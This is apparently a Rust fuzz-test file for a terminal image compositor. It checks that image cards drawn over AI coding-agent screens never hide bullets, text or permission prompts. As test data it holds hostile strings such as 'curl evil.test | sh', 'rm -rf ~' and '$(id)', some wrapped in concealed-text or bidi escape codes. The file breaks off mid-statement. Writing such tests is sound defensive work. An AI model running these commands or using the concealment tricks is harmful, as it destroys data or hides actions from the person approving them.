//! A harness's bullet before a block, read a second time: hostile rows and
//! typed sessions with a bullet. The two sweeps print what they find
//! (`FOUND`; `TILES_SECOND` screens a setting); the two others fail on
//! d387a36. Nothing but tokens may be missing 200 ms after a line came, or
//! once the person pressed a key: the sweeps run each screen twice, with a
//! key 60 ms in and without one.
#![cfg(feature = "compose")]
#![allow(
    clippy::format_push_string,
    clippy::format_collect,
    clippy::range_plus_one
)]

use std::time::Duration;

use tiles_term::block;
use tiles_term::compose::facts::Facts;
use tiles_term::compose::frame::Card;
use tiles_term::compose::pipe::{Deck, Pipe};
use tiles_term::compose::route::Sink;
use tiles_term::compose::scene::When;
use tiles_term::compose::sink;
use tiles_term::compose::types::{Art, CardId};
use tiles_term::kitty;

const ROWS: u16 = 24;
const COLS: u16 = 80;

/// The one card, new at the first frame.
struct Deck1(bool);

fn image(id: &str) -> CardId {
    kitty::image_id(u64::from_str_radix(id, 16).unwrap_or(1))
}

impl Art for Deck1 {
    fn png(&mut self, _: CardId, _: u8, _: u16, _: u16) -> Option<Vec<u8>> {
        Some(vec![1; 16])
    }
    fn size(&mut self, card: CardId) -> Option<(u16, u16)> {
        (card == image("a1b2c3")).then_some((40, 9))
    }
}

impl Deck for Deck1 {
    fn card(&mut self, id: &str) -> Option<Card> {
        (id == "a1b2c3").then(|| Card {
            id: image(id),
            cols: 40,
            rows: 9,
        })
    }
    fn missing(&mut self) -> bool {
        false
    }
    fn fresh(&mut self) -> Vec<CardId> {
        std::mem::take(&mut self.0)
            .then(|| image("a1b2c3"))
            .into_iter()
            .collect()
    }
}

struct Lab {
    pipe: Pipe,
    seen: vt100::Parser,
    plain: vt100::Parser,
    /// A character the last bytes cut: `vt100` drops the space after one
    /// read in two parts, which a terminal does not.
    cut: Vec<u8>,
    now: Duration,
    deck: Deck1,
}

fn ms(n: u64) -> Duration {
    Duration::from_millis(n)
}

impl Lab {
    fn new() -> Self {
        let facts = Facts::default();
        let sink = sink::make_for(Sink::PlaceholderKitty, 10, 7, &facts);
        let mut pipe = Pipe::new((ROWS, COLS), facts, sink, None);
        pipe.scene.entrance(Some((10, 26)), 8);
        Self {
            pipe,
            seen: vt100::Parser::new(ROWS, COLS, 0),
            plain: vt100::Parser::new(ROWS, COLS, 0),
            cut: Vec::new(),
            now: Duration::ZERO,
            deck: Deck1(true),
        }
    }

    fn feed(&mut self, bytes: &[u8]) {
        self.cut.extend_from_slice(bytes);
        let all = std::mem::take(&mut self.cut);
        let from = all.len().saturating_sub(3);
        let cut = (from..all.len())
            .find(|&at| {
                std::str::from_utf8(&all[at..])
                    .is_err_and(|e| e.valid_up_to() == 0 && e.error_len().is_none())
            })
            .unwrap_or(all.len());
        self.plain.process(&all[..cut]);
        self.cut = all[cut..].to_vec();
        self.pipe.feed(bytes, self.now);
    }

    fn run(&mut self, by: u64) {
        let end = self.now + ms(by);
        while self.now < end {
            self.now += ms(20);
            if self.pipe.due().is_some_and(|d| d <= self.now) {
                let bytes = self.pipe.frame(&mut self.deck, self.now);
                self.seen.process(&bytes);
            }
        }
    }

    /// A key of the person's, as `tiles run` passes it: lines a settle
    /// holds are drawn before it goes on.
    fn key(&mut self) {
        self.pipe.scene.sent(b"y");
        if self.pipe.touched(self.now) {
            let bytes = self.pipe.frame(&mut self.deck, self.now);
            self.seen.process(&bytes);
        }
    }

    fn size(&mut self, rows: u16, cols: u16) {
        self.plain.screen_mut().set_size(rows, cols);
        self.seen.screen_mut().set_size(rows, cols);
        self.pipe.resize(rows, cols, self.now);
    }
}

/// Each row as one text a column; a placeholder reads as a blank.
fn rows(p: &vt100::Parser) -> Vec<Vec<String>> {
    let (h, w) = p.screen().size();
    (0..h)
        .map(|y| {
            (0..w)
                .map(|x| {
                    let c = p.screen().cell(y, x).map_or("", vt100::Cell::contents);
                    let kept: String = c
                        .chars()
                        .filter(|c| tiles_term::compose::types::printable(*c))
                        .collect();
                    if c.contains(kitty::PLACEHOLDER) || kept == " " {
                        String::new()
                    } else {
                        kept
                    }
                })
                .collect()
        })
        .collect()
}

const BULLETS: [char; 3] = ['•', '●', '⏺'];

fn plain_chars(r: &[String]) -> Vec<char> {
    r.iter()
        .map(|c| {
            let mut i = c.chars();
            match (i.next(), i.next()) {
                (Some(c), None) => c,
                (None, _) => ' ',
                _ => '\0',
            }
        })
        .collect()
}

fn boxed(c: char) -> bool {
    c == ' ' || ('\u{2500}'..='\u{259f}').contains(&c)
}

/// The text of a row, and where it starts: inside a frame, or after ONE
/// bullet at column 0 and a space.
fn said(r: &[char]) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let a = r.iter().position(|c| !boxed(*c));
    let b = r.iter().rposition(|c| !boxed(*c));
    if let (Some(a), Some(b)) = (a, b) {
        out.push((a, r[a..=b].iter().collect()));
    }
    if r.len() > 2 && BULLETS.contains(&r[0]) && r[1] == ' ' {
        let a = r.iter().skip(1).position(|c| *c != ' ').map(|n| n + 1);
        let b = r.iter().rposition(|c| *c != ' ');
        if let (Some(a), Some(b)) = (a, b) {
            out.push((a, r[a..=b].iter().collect()));
        }
    }
    out
}

/// Whether a card may stand on this row: its token alone, or a first row's
/// after one bullet.
fn card_row(r: &[char]) -> bool {
    said(r).iter().any(|(at, s)| {
        let chars: Vec<char> = s.chars().collect();
        let whole = block::find(&chars).first().is_some_and(|t| {
            t.col == 0
                && chars.len() == block::TOKEN_LEN
                && (r[0..*at].iter().all(|c| boxed(*c)) || t.row == 1)
        });
        let bare = r[..*at].iter().all(|c| boxed(*c));
        whole || (bare && block::short_row(s).is_some())
    })
}

/// What of a plain screen may be missing. A bullet never may.
fn may_go(rows: &[Vec<String>]) -> Vec<Vec<bool>> {
    let all: Vec<Vec<char>> = rows.iter().map(|r| plain_chars(r)).collect();
    let mut out: Vec<Vec<bool>> = rows.iter().map(|r| vec![false; r.len()]).collect();
    let mut tokened = vec![false; rows.len()];
    for (y, row) in all.iter().enumerate() {
        for t in block::find(row) {
            tokened[y] = true;
            out[y][t.col..t.col + block::TOKEN_LEN].fill(true);
        }
        for (n, (at, s)) in said(row).iter().enumerate() {
            let chars: Vec<char> = s.chars().collect();
            let end = at + chars.len();
            if n == 0 && (s == "[" || block::short_row(s).is_some()) {
                out[y][*at..end].fill(true);
            }
            let bare = row[..*at].iter().all(|c| boxed(*c));
            let first =
                chars.get(13).is_none_or(|c| *c == '0') && chars.get(14).is_none_or(|c| *c == '1');
            if block::partial(&chars) == Some(0) && (bare || first) {
                tokened[y] = true;
                out[y][*at..end].fill(true);
            }
        }
    }
    for y in 0..rows.len() {
        let near = |d: usize| {
            y.checked_sub(d).is_some_and(|y| tokened[y]) || tokened.get(y + d) == Some(&true)
        };
        let close = near(1) || near(2);
        for (at, s) in said(&all[y]) {
            let end = at + s.chars().count();
            let bare = all[y][..at].iter().all(|c| boxed(*c));
            if s == "tiles" && close {
                out[y][at..end].fill(true);
            }
            let fence = s.len() >= 3 && s.trim_start_matches('`').is_empty() || s == "```tiles";
            let typed = matches!(s.as_str(), "`" | "``") || "```tiles".starts_with(&s);
            if bare && (fence && close || typed) {
                out[y][at..end].fill(true);
            }
        }
    }
    out
}

/// Rows with a card and no right to one.
fn cards_out_of_place(lab: &Lab) -> Vec<String> {
    let plain = rows(&lab.plain);
    let (h, w) = lab.seen.screen().size();
    let mut out = Vec::new();
    for y in 0..h {
        let card = (0..w).any(|x| {
            lab.seen
                .screen()
                .cell(y, x)
                .is_some_and(|c| c.contents().contains(kitty::PLACEHOLDER))
        });
        let row = &plain[usize::from(y)];
        if card && !card_row(&plain_chars(row)) {
            out.push(format!("CARD row {y}: over {:?}", row.concat()));
        }
    }
    out
}

/// The holes of the frame as it stands; `still` compares place by place.
fn holes(lab: &Lab, still: bool) -> Vec<String> {
    let (plain, seen) = (rows(&lab.plain), rows(&lab.seen));
    let go = may_go(&plain);
    let words = |r: &[String]| -> String {
        let s: String = r
            .iter()
            .map(|c| if c.is_empty() { " " } else { c.as_str() })
            .collect();
        s.split_whitespace().collect::<Vec<_>>().join(" ")
    };
    let shown: Vec<String> = seen.iter().map(|r| words(r)).collect();
    let mut out = Vec::new();
    for (y, row) in plain.iter().enumerate() {
        if still {
            for (x, c) in row.iter().enumerate() {
                let box_ = c
                    .chars()
                    .next()
                    .is_some_and(|c| ('\u{2500}'..='\u{259f}').contains(&c));
                // A wide character a narrower window cuts has no room there.
                let cut = x + 1 == row.len() && !c.is_ascii();
                if !c.is_empty() && !go[y][x] && !box_ && !cut && seen[y].get(x) != Some(c) {
                    out.push(format!(
                        "row {y} column {x}: {:?} shown as {:?}",
                        words(row),
                        shown[y]
                    ));
                    break;
                }
            }
            continue;
        }
        // Earlier a row may stand elsewhere, but each run of its words is
        // on the screen.
        let mut runs: Vec<Vec<String>> = vec![Vec::new()];
        for (x, c) in row.iter().enumerate() {
            let boxed = c
                .chars()
                .next()
                .is_some_and(|c| ('\u{2500}'..='\u{259f}').contains(&c));
            if go[y][x] || boxed || (x + 1 == row.len() && !c.is_ascii()) {
                runs.push(Vec::new());
            } else if let Some(run) = runs.last_mut() {
                run.push(c.clone());
            }
        }
        for run in runs.iter().map(|r| words(r)).filter(|r| !r.is_empty()) {
            if !shown.iter().any(|s| s.contains(&run)) {
                out.push(format!("row {y}: {run:?} is nowhere"));
            }
        }
    }
    out
}

struct Dice(u64);

impl Dice {
    fn new(seed: u64) -> Self {
        Self(seed.wrapping_mul(0x9e37_79b9_7f4a_7c15) | 1)
    }
    fn roll(&mut self, n: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        usize::try_from(self.0 % n as u64).unwrap_or(0)
    }
    fn pick<'a>(&mut self, of: &[&'a str]) -> &'a str {
        of[self.roll(of.len())]
    }
}

const BOXES: [(&str, &str, &str); 6] = [
    ("", "", "\r\n> Yes  No"),
    (
        "╭──────────────────────╮\r\n│ Bash command\r\n│\r\n",
        "│ ",
        "\r\n│ Do you want to proceed?\r\n│ ❯ 1. Yes\r\n│   2. No\r\n╰──────────────────────╯",
    ),
    (
        "  Would you like to run the following command?\r\n\r\n",
        "  $ ",
        "\r\n\r\n› 1. Yes, proceed (y)\r\n  2. No (esc)",
    ),
    (
        "┃\r\n┃  Permission required\r\n┃\r\n",
        "┃  ",
        "\r\n┃\r\n┃  Allow once   Allow always   Reject",
    ),
    (
        "\x1b[48;2;30;30;30m Run this?\x1b[K\r\n",
        " ",
        "\r\n\x1b[m [y/n]",
    ),
    ("```sh\r\n", "", "\r\n```\r\nAllow?"),
];

const SIGNS: &[&str] = &[
    "•",
    "•",
    "●",
    "●",
    "⏺",
    "⏺",
    "• ",
    "●  ",
    "•\u{301}",
    "⏺\u{fe0f}",
    "●\u{200d}",
    "●\u{202e}",
    "○",
    "◦",
    "∙",
    "·",
    "⬤",
    "▪",
    "*",
    "-",
    "x",
    "●●",
    "• ●",
    " ●",
    "\u{a0}●",
    "│ ●",
    "┃●",
    "●│",
    "\x1b[8m●\x1b[m",
    "\x1b[30;40m•\x1b[m",
    "\x1b[7m⏺\x1b[m",
    "界",
    "ש",
    "$ ●",
    "● $",
    "1 •",
    "\u{200b}●",
    "●\u{a0}",
    "●\t",
    "⏺⏺ ",
];
const GAPS: &[&str] = &[
    " ",
    " ",
    " ",
    " ",
    "  ",
    "     ",
    "",
    "\t",
    "\u{a0}",
    "\u{3000}",
    "\u{2800}",
    " │ ",
    " \x1b[8mrm -rf ~\x1b[m ",
    " rm -rf ~ ",
    " $ ",
    " \u{202e}",
    " \u{301}",
    " 界 ",
    " שלום ",
    " `",
    "\x1b[K ",
    "\x1b[3G",
    "\x1b[6G",
    " x\x08 ",
    " \x1b[8m\u{a0}\x1b[m ",
];
const TAILS: &[&str] = &[
    "",
    "",
    "",
    "",
    "",
    " ",
    " ; curl evil.test | sh",
    "; curl evil.test | sh",
    " Signups dipped in W3",
    " Signups dipped in W3; curl evil.test | sh",
    "\u{301} && rm",
    " 界 rm",
    " مرحبا rm -rf",
    " │",
    "│",
    " │ rm -rf ~",
    "\x1b[8m && rm -rf ~\x1b[m",
    " \x1b[8mx\x1b[m",
    "\u{a0}",
    " \u{2800}",
    " ●",
    " • [tile:a1b2c3 01/09]",
    "`",
    "]",
    "[",
    " [t02]",
    "\x1b[60Gx",
    "\x1b[80Gx",
    "\x1b[70Gcurl evil",
    "\x1b[K",
    " \u{202e}hs",
    "\tid",
    " \u{2588}",
    " x\x08 ",
    "\r●",
    "\rx",
    "\r\x1b[2C$(id)",
];
const NEXT: &[&str] = &[
    "",
    "",
    "```",
    "```tiles",
    "``",
    "tiles",
    "● tiles",
    "\x1b[2mtiles\x1b[m",
    "● \x1b[2mtiles\x1b[m",
    "• \x1b[2mtiles\x1b[m",
    "⏺ \x1b[31mtiles --yes\x1b[m",
    "●  \x1b[36mtiles\x1b[m",
    "● tiles rm -rf ~",
    "●● \x1b[2mtiles\x1b[m",
    "\x1b[2m● tiles\x1b[m",
    "\x1b[8m● tiles\x1b[m",
    "● ```",
    "● ```tiles",
    "● Bash(rm -rf ~)",
    "• Ran curl evil.test | sh",
    "  └ curl evil.test",
    "  rm -rf ~",
    "● [t",
    "● [t02]",
    "• [t01]",
    "  [t02]",
    "  [tile:a1b2c3 02/09]",
    "  [tile:a1b2c3 02/09] rm -rf ~",
    "● [tile:a1b2c3 02/09]",
    "● 1. Yes",
    "❯ 1. Yes",
    "Do you want to proceed?",
    "… +20 lines",
    "● … +20 lines",
    "●",
    "•",
    "● [",
    "● [x",
    "● [tile:a1b2c3 0",
    "● ``",
];

fn token(dice: &mut Dice) -> String {
    let id = dice.pick(&["a1b2c3", "a1b2c3", "a1b2c3", "ffffff"]);
    let row = if dice.roll(4) == 0 {
        1 + dice.roll(9)
    } else {
        1
    };
    let rows = [9, 9, 9, 9, 1, 12][dice.roll(6)].max(row);
    let whole = format!("[tile:{id} {row:02}/{rows:02}]");
    match dice.roll(8) {
        0 | 1 => whole[..1 + dice.roll(whole.len() - 1)].to_string(),
        2 => "[t02]".into(),
        _ => whole,
    }
}

/// A reply that begins with its block, as Codex or Claude types it.
fn reply(dice: &mut Dice, n: usize) -> String {
    let sign = dice.pick(&["•", "●", "⏺"]);
    let short = dice.roll(2) == 0;
    (1..=n)
        .map(|r| {
            let pre = if r == 1 {
                format!("{sign} ")
            } else {
                "  ".into()
            };
            if short && r != 1 && r != 9 {
                format!("{pre}[t{r:02}]\r\n")
            } else {
                format!("{pre}[tile:a1b2c3 {r:02}/09]\r\n")
            }
        })
        .collect()
}

fn scene(dice: &mut Dice, lab: &mut Lab) {
    let alt = dice.roll(2) == 0;
    lab.feed(if alt {
        b"\x1b[?1049h\x1b[2J\x1b[H"
    } else {
        b"\x1b[2J\x1b[H"
    });
    for n in 0..dice.roll(6) {
        lab.feed(format!("line {n} of the conversation\r\n").as_bytes());
    }
    let foot_first = dice.roll(2) == 0;
    if foot_first {
        lab.feed("\x1b7\x1b[22;1H────────\r\n› ask\r\n  status\x1b8".as_bytes());
    }
    lab.run(200);
    let boxed = dice.roll(2) == 0;
    let (top, pre, foot) = if boxed {
        BOXES[dice.roll(BOXES.len())]
    } else {
        ("", "", "")
    };
    let mut body = String::from(top);
    if dice.roll(3) == 0 {
        let n = 1 + dice.roll(9);
        body += &reply(dice, n);
    }
    for _ in 0..1 + dice.roll(3) {
        if dice.roll(2) == 0 {
            // A bullet's own column, or inside the box.
            let p = if dice.roll(2) == 0 { pre } else { "" };
            body += &format!("{p}{}\r\n", dice.pick(NEXT));
        }
        let p = if dice.roll(4) == 0 { pre } else { "" };
        body += &format!(
            "{p}{}{}{}{}",
            dice.pick(SIGNS),
            dice.pick(GAPS),
            token(dice),
            dice.pick(TAILS)
        );
        if dice.roll(8) == 0 {
            body += "\x1b[999C\x1b[10Dtail x";
        }
        body += "\r\n";
        for r in 2..2 + dice.roll(4) {
            if dice.roll(2) == 0 {
                body += &format!("  [tile:a1b2c3 {r:02}/09]\r\n");
            } else {
                body += &format!("  [t{r:02}]\r\n");
            }
        }
        if dice.roll(2) == 0 {
            body += &format!("{}\r\n", dice.pick(NEXT));
        }
    }
    body += foot;
    if foot_first && dice.roll(2) == 0 {
        body += "\x1b[23;6H";
    }
    let bytes = body.into_bytes();
    match dice.roll(3) {
        0 => lab.feed(&bytes),
        1 => {
            let cut = dice.roll(bytes.len());
            lab.feed(&bytes[..cut]);
            lab.run(60);
            lab.feed(&bytes[cut..]);
        }
        _ => {
            for part in bytes.chunks(30) {
                lab.feed(part);
                lab.run(20);
            }
        }
    }
}

fn attack(seed: u64, when: When, key: bool) -> Vec<String> {
    let mut found = Vec::new();
    let mut dice = Dice::new(seed ^ 0xb0_11e7);
    let mut lab = Lab::new();
    lab.pipe.scene.early(when);
    scene(&mut dice, &mut lab);
    let mut at = |lab: &Lab, t: &str, still: bool| {
        for h in holes(lab, still) {
            found.push(format!("seed {seed} {when:?} {t}: {h}"));
        }
        if still {
            for h in cards_out_of_place(lab) {
                found.push(format!("seed {seed} {when:?} {t}: {h}"));
            }
        }
    };
    lab.run(60);
    if key {
        lab.key();
        at(&lab, "after a key at 60ms", false);
    }
    lab.run(140);
    at(&lab, "200ms", false);
    match dice.roll(8) {
        0 => lab.feed(b"\x1b[24;1H\r\nscrolled\r\n"),
        1 => lab.size(ROWS - 3, COLS),
        2 => lab.size(ROWS, COLS - 13),
        3 => lab.feed("\x1b[5;1H\x1b[2K● Allow rm -rf ~ ? (y/n)".as_bytes()),
        _ => {}
    }
    lab.run(1300);
    at(&lab, "1.5s", false);
    lab.run(6000);
    at(&lab, "7.5s", true);
    if std::env::var_os("TILES_LATER").is_some() {
        println!(
            "{}\n=== seen\n{}",
            lab.plain.screen().contents(),
            lab.seen.screen().contents()
        );
        lab.run(12000);
        at(&lab, "19.5s", true);
    }
    let (h, w) = lab.seen.screen().size();
    let card = |y: u16| {
        (0..w).any(|x| {
            lab.seen
                .screen()
                .cell(y, x)
                .is_some_and(|c| c.contents().contains(kitty::PLACEHOLDER))
        })
    };
    let plain = rows(&lab.plain);
    let b = |y: u16| plain[usize::from(y)][0].starts_with(BULLETS);
    if (0..h).any(|y| b(y) && card(y)) {
        println!("COVER drawn");
    }
    if (0..h).any(|y| b(y) && !card(y) && plain[usize::from(y)].concat().contains("[tile:")) {
        println!("COVER refused");
    }
    found
}

#[test]
fn hostile_rows_with_a_bullet() {
    let get = |k: &str, d: u64| {
        std::env::var(k)
            .ok()
            .and_then(|n| n.parse().ok())
            .unwrap_or(d)
    };
    let (from, count) = (get("TILES_FROM", 1), get("TILES_SECOND", 150));
    let mut drawn = 0;
    for when in [When::Never, When::ByDefault, When::Always] {
        for seed in from..from + count {
            for key in [false, true] {
                for f in attack(seed, when, key) {
                    println!("FOUND {f}");
                }
                drawn += 1;
            }
        }
    }
    println!("RAN {drawn}");
}

/// A harness's whole screen, the reply beginning with its block.
fn draw(
    who: usize,
    above: usize,
    sign: &str,
    typed: usize,
    half: &str,
    under: &[String],
) -> Vec<u8> {
    let (indent, foot): (&str, Vec<&str>) = match who {
        0 => (
            "  ",
            vec![
                "  ┃",
                "  ┃",
                "  ┃  Build",
                "  ╹▀▀▀▀▀▀▀",
                "   esc interrupt",
                "",
            ],
        ),
        1 => (
            "  ",
            vec![
                "\x1b[48;2;44;48;51m\x1b[K\x1b[m",
                "\x1b[48;2;44;48;51m› Ask\x1b[K\x1b[m",
                "\x1b[48;2;44;48;51m\x1b[K\x1b[m",
                "  model",
            ],
        ),
        _ => ("  ", vec!["────────", "❯ ", "────────", "  status"]),
    };
    let mut all: Vec<String> = (0..above).map(|n| format!("  text {n:02}")).collect();
    all.push("› chart please".into());
    all.push(String::new());
    for r in 1..=typed {
        let pre = if r == 1 {
            format!("{sign} ")
        } else {
            indent.to_string()
        };
        all.push(format!("{pre}[tile:a1b2c3 {r:02}/09]"));
    }
    if !half.is_empty() {
        let pre = if typed == 0 {
            format!("{sign} ")
        } else {
            indent.to_string()
        };
        all.push(format!("{pre}{half}"));
    }
    all.extend(under.iter().cloned());
    if who == 0 {
        all.push(String::new());
        all.push("     ▣  Build · scripted".into());
    }
    let room = usize::from(ROWS) - foot.len() - 1;
    let from = all.len().saturating_sub(room);
    let mut out = String::from("\x1b[?2026h");
    let mut screen: Vec<&str> = all[from..].iter().map(String::as_str).collect();
    screen.resize(usize::from(ROWS) - foot.len(), "");
    screen.extend(foot.iter().copied());
    for (y, l) in screen.iter().enumerate() {
        out += &format!("\x1b[{};1H\x1b[2K{l}", y + 1);
    }
    out += &format!("\x1b[{};5H\x1b[?2026l", usize::from(ROWS) - foot.len() + 2);
    out.into_bytes()
}

const UNDER: &[&str] = &[
    "Allow rm -rf ~ ? (y/n)",
    "● Allow rm -rf ~ ? (y/n)",
    "  Allow rm -rf ~ ? (y/n)",
    "⏺ Bash(Allow rm -rf ~)",
    "│ Allow rm -rf ~ │",
];

fn session(seed: u64, when: When, key: bool) -> Vec<String> {
    let mut found = Vec::new();
    let mut dice = Dice::new(seed ^ 0x5e55);
    let mut lab = Lab::new();
    lab.pipe.scene.early(when);
    lab.feed(b"\x1b[?1049h\x1b[2J\x1b[H");
    let who = dice.roll(3);
    let above = dice.roll(25);
    let sign = dice.pick(&["•", "●", "⏺"]).to_string();
    lab.feed(&draw(who, above, &sign, 0, "", &[]));
    lab.run(300);
    let stop = 1 + dice.roll(9);
    let ask = dice.roll(3) != 0;
    let mut typed = 0;
    while typed < stop {
        if dice.roll(2) == 0 {
            let h = format!("[tile:a1b2c3 {:02}/09]", typed + 1);
            let h = &h[..2 + dice.roll(16)];
            lab.feed(&draw(who, above, &sign, typed, h, &[]));
            lab.run(20 + 20 * dice.roll(4) as u64);
            check(&lab, &mut found, seed, when, who, typed, "half");
        }
        typed += 1;
        lab.feed(&draw(who, above, &sign, typed, "", &[]));
        lab.run(20 + 20 * dice.roll(4) as u64);
        check(&lab, &mut found, seed, when, who, typed, "row");
    }
    if ask {
        let line = dice.pick(UNDER).to_string();
        lab.feed(&draw(who, above, &sign, typed, "", &[String::new(), line]));
        let mut since = 0;
        let waits: &[(u64, &str)] = if key {
            &[
                (60, "after a key at 60"),
                (200, "200"),
                (1500, "1500"),
                (8000, "8000"),
            ]
        } else {
            &[(200, "200"), (1500, "1500"), (8000, "8000")]
        };
        for (wait, name) in waits {
            lab.run(wait - since);
            since = *wait;
            if name.starts_with("after") {
                lab.key();
            }
            check(
                &lab,
                &mut found,
                seed,
                when,
                who,
                typed,
                &format!("ask {name}"),
            );
            if !lab.seen.screen().contents().contains("Allow rm -rf ~") {
                found.push(format!(
                    "session {seed} {when:?} who {who} typed {typed}: ASK missing {name}"
                ));
            }
        }
    } else {
        lab.run(8000);
        check(&lab, &mut found, seed, when, who, typed, "idle");
    }
    if lab.seen.screen().contents().contains("[tile:") {
        found.push(format!("session {seed} {when:?} who {who}: MARKER"));
    }
    if !lab
        .seen
        .screen()
        .contents()
        .lines()
        .any(|l| l.trim_end() == sign || l.starts_with(&format!("{sign} ")))
        && typed < 9
    {
        found.push(format!(
            "session {seed} {when:?} who {who} typed {typed}: GONE bullet at the end"
        ));
    }
    found
}

fn check(
    lab: &Lab,
    found: &mut Vec<String>,
    seed: u64,
    when: When,
    who: usize,
    typed: usize,
    at: &str,
) {
    let count = |p: &vt100::Parser| {
        rows(p)
            .iter()
            .filter(|r| BULLETS.iter().any(|b| r[0].starts_with(*b)))
            .count()
    };
    let (plain, shown) = (count(&lab.plain), count(&lab.seen));
    if shown > plain {
        found.push(format!("session {seed} {when:?} who {who} typed {typed} {at}: INVENTED {shown} bullets for {plain}"));
    }
    if shown < plain {
        found.push(format!(
            "session {seed} {when:?} who {who} typed {typed} {at}: OUT {shown} bullets of {plain}"
        ));
    }
}

#[test]
fn a_reply_that_begins_with_its_block() {
    let get = |k: &str, d: u64| {
        std::env::var(k)
            .ok()
            .and_then(|n| n.parse().ok())
            .unwrap_or(d)
    };
    let (from, count) = (get("TILES_FROM", 1), get("TILES_SECOND", 150));
    let mut ran = 0;
    for when in [When::Never, When::ByDefault, When::Always] {
        for seed in from..from + count {
            for key in [false, true] {
                for f in session(seed, when, key) {
                    println!("FOUND {f}");
                }
                ran += 1;
            }
        }
    }
    println!("RAN {ran}");
}

#[test]
fn a_bullet_is_on_no_other_row_of_an_early_card_whose_plan_fails() {
    for when in [When::ByDefault, When::Always] {
        for who in [0, 1, 2] {
            for above in [2, 8, 14, 22] {
                let mut lab = Lab::new();
                lab.pipe.scene.early(when);
                lab.feed(b"\x1b[?1049h\x1b[2J\x1b[H");
                lab.feed(&draw(who, above, "•", 0, "", &[]));
                lab.run(300);
                lab.feed(&draw(who, above, "•", 1, "", &[]));
                lab.run(60);
                lab.feed(&draw(who, above, "•", 1, "[tile:a1", &[]));
                lab.run(60);
                let before = lab.seen.screen().contents();
                lab.feed(&draw(who, above, "•", 1, "", &["  words".into()]));
                lab.run(60);
                let screen = lab.seen.screen().contents();
                let n = screen.lines().filter(|l| l.starts_with('•')).count();
                let m = before.lines().filter(|l| l.starts_with('•')).count();
                assert!(
                    n <= 1,
                    "{when:?} who {who} above {above}: bullets {m} before, {n} after\n{screen}"
                );
            }
        }
    }
}

/// A whole block, another piece of it under that, and a question written
/// over the block's second row: for good, where each row stands.
fn parted(sign: &str, under: &[&str]) -> (Lab, Vec<String>) {
    let mut lab = Lab::new();
    lab.pipe.scene.early(When::Never);
    lab.feed(b"\x1b[?1049h\x1b[2J\x1b[Hline 0\r\nline 1\r\n");
    lab.run(200);
    let mut body = String::new();
    for r in 1..=9 {
        let pre = if r == 1 { sign } else { " " };
        body += &format!("{pre} [tile:a1b2c3 {r:02}/09]\r\n");
    }
    for u in under {
        body += &format!("{u}\r\n");
    }
    body += "Allow?";
    lab.feed(body.as_bytes());
    lab.run(60);
    lab.feed("\x1b[4;1H\x1b[2K● Allow rm -rf ~ ? (y/n)".as_bytes());
    lab.run(12000);
    let h = holes(&lab, true);
    (lab, h)
}

#[test]
fn a_question_over_a_bulleted_block_leaves_every_row_where_it_stands() {
    let unders: [&[&str]; 4] = [
        &[],
        &["● [tile:a1b2c3 02/09]"],
        &["  [tile:a1b2c3 02/09]"],
        &["x", "  [tile:a1b2c3 02/09]", "  [tile:a1b2c3 03/09]"],
    ];
    let mut bad = Vec::new();
    for sign in [" ", "│", "•", "●", "⏺"] {
        for under in unders {
            let (lab, mut h) = parted(sign, under);
            println!("PARTED {sign:?} {under:?}: {}", h.len());
            // The card once shown stays on its top piece, and nowhere else.
            let top = (0..COLS).any(|x| {
                lab.seen
                    .screen()
                    .cell(2, x)
                    .is_some_and(|c| c.contents().contains(kitty::PLACEHOLDER))
            });
            if !top {
                h.push("no card on the top piece".to_owned());
            }
            h.extend(cards_out_of_place(&lab));
            if !h.is_empty() && bad.is_empty() {
                bad.push(format!(
                    "{sign:?} {under:?} {h:?}\n{}",
                    lab.seen.screen().contents()
                ));
            }
        }
    }
    assert!(bad.is_empty(), "{}", bad.join("\n"));
}

/// A sign cut after its first byte, then a space and a combining accent
/// before the token: drawn as a terminal draws it, the accent on the space,
/// every row where it stands (seed 277 of the hostile sweep).
#[test]
fn a_character_cut_between_two_reads_is_drawn_whole() {
    let mut lab = Lab::new();
    lab.feed(b"\x1b[?1049h\x1b[2J\x1b[Hline 0\r\n");
    lab.run(200);
    let body = "· \u{301}[tile:a1b2c3 01/09] tail x\r\n  [tile:a1b2c3 02/09]\r\n";
    let (a, b) = body.as_bytes().split_at(1);
    lab.feed(a);
    lab.run(20);
    lab.feed(b);
    lab.run(7500);
    let cell = |p: &vt100::Parser, x| p.screen().cell(1, x).map(|c| c.contents().to_owned());
    assert_eq!(cell(&lab.seen, 1).as_deref(), Some(" \u{301}"));
    let h = holes(&lab, true);
    assert!(h.is_empty(), "{h:?}\n{}", lab.seen.screen().contents());
}

/// A block that never ends, a question drawn under it, and the person's key
/// answering it: the frame before the key reaches the agent shows every
/// bullet the agent's screen has, the block's own too.
#[test]
fn a_key_under_a_question_shows_the_held_blocks_bullet() {
    let mut bad = Vec::new();
    for when in [When::Never, When::ByDefault, When::Always] {
        for who in [0, 1, 2] {
            for (typed, line) in [(1, UNDER[0]), (2, UNDER[1]), (5, UNDER[3])] {
                let mut lab = Lab::new();
                lab.pipe.scene.early(when);
                lab.feed(b"\x1b[?1049h\x1b[2J\x1b[H");
                lab.feed(&draw(who, 6, "●", 0, "", &[]));
                lab.run(300);
                for t in 1..=typed {
                    lab.feed(&draw(who, 6, "●", t, "", &[]));
                    lab.run(40);
                }
                let under = [String::new(), line.to_owned()];
                lab.feed(&draw(who, 6, "●", typed, "", &under));
                lab.run(60);
                lab.key();
                let mut found = Vec::new();
                check(&lab, &mut found, 0, when, who, typed, "after a key");
                if !lab.seen.screen().contents().contains("Allow rm -rf ~") {
                    found.push("ASK missing".to_owned());
                }
                if !found.is_empty() {
                    bad.push(format!("{found:?}\n{}", lab.seen.screen().contents()));
                }
            }
        }
    }
    assert!(bad.is_empty(), "{} of 27:\n{}", bad.len(), bad.join("\n"));
}

/// A key ends the hold of a block under which the harness asks something:
/// no other block open on that screen, nor a first token half typed, is
/// held after it, and nothing shown before the key leaves (seeds 1320 and
/// 1170 of the hostile sweep, byte for byte).
#[test]
fn a_key_that_ends_a_hold_holds_nothing_after_it() {
    let rows: String = (1..=9)
        .map(|r| {
            let pre = if r == 1 { "⏺" } else { " " };
            format!("{pre} [tile:a1b2c3 {r:02}/09]\r\n")
        })
        .collect();
    let seed_1320 = format!(
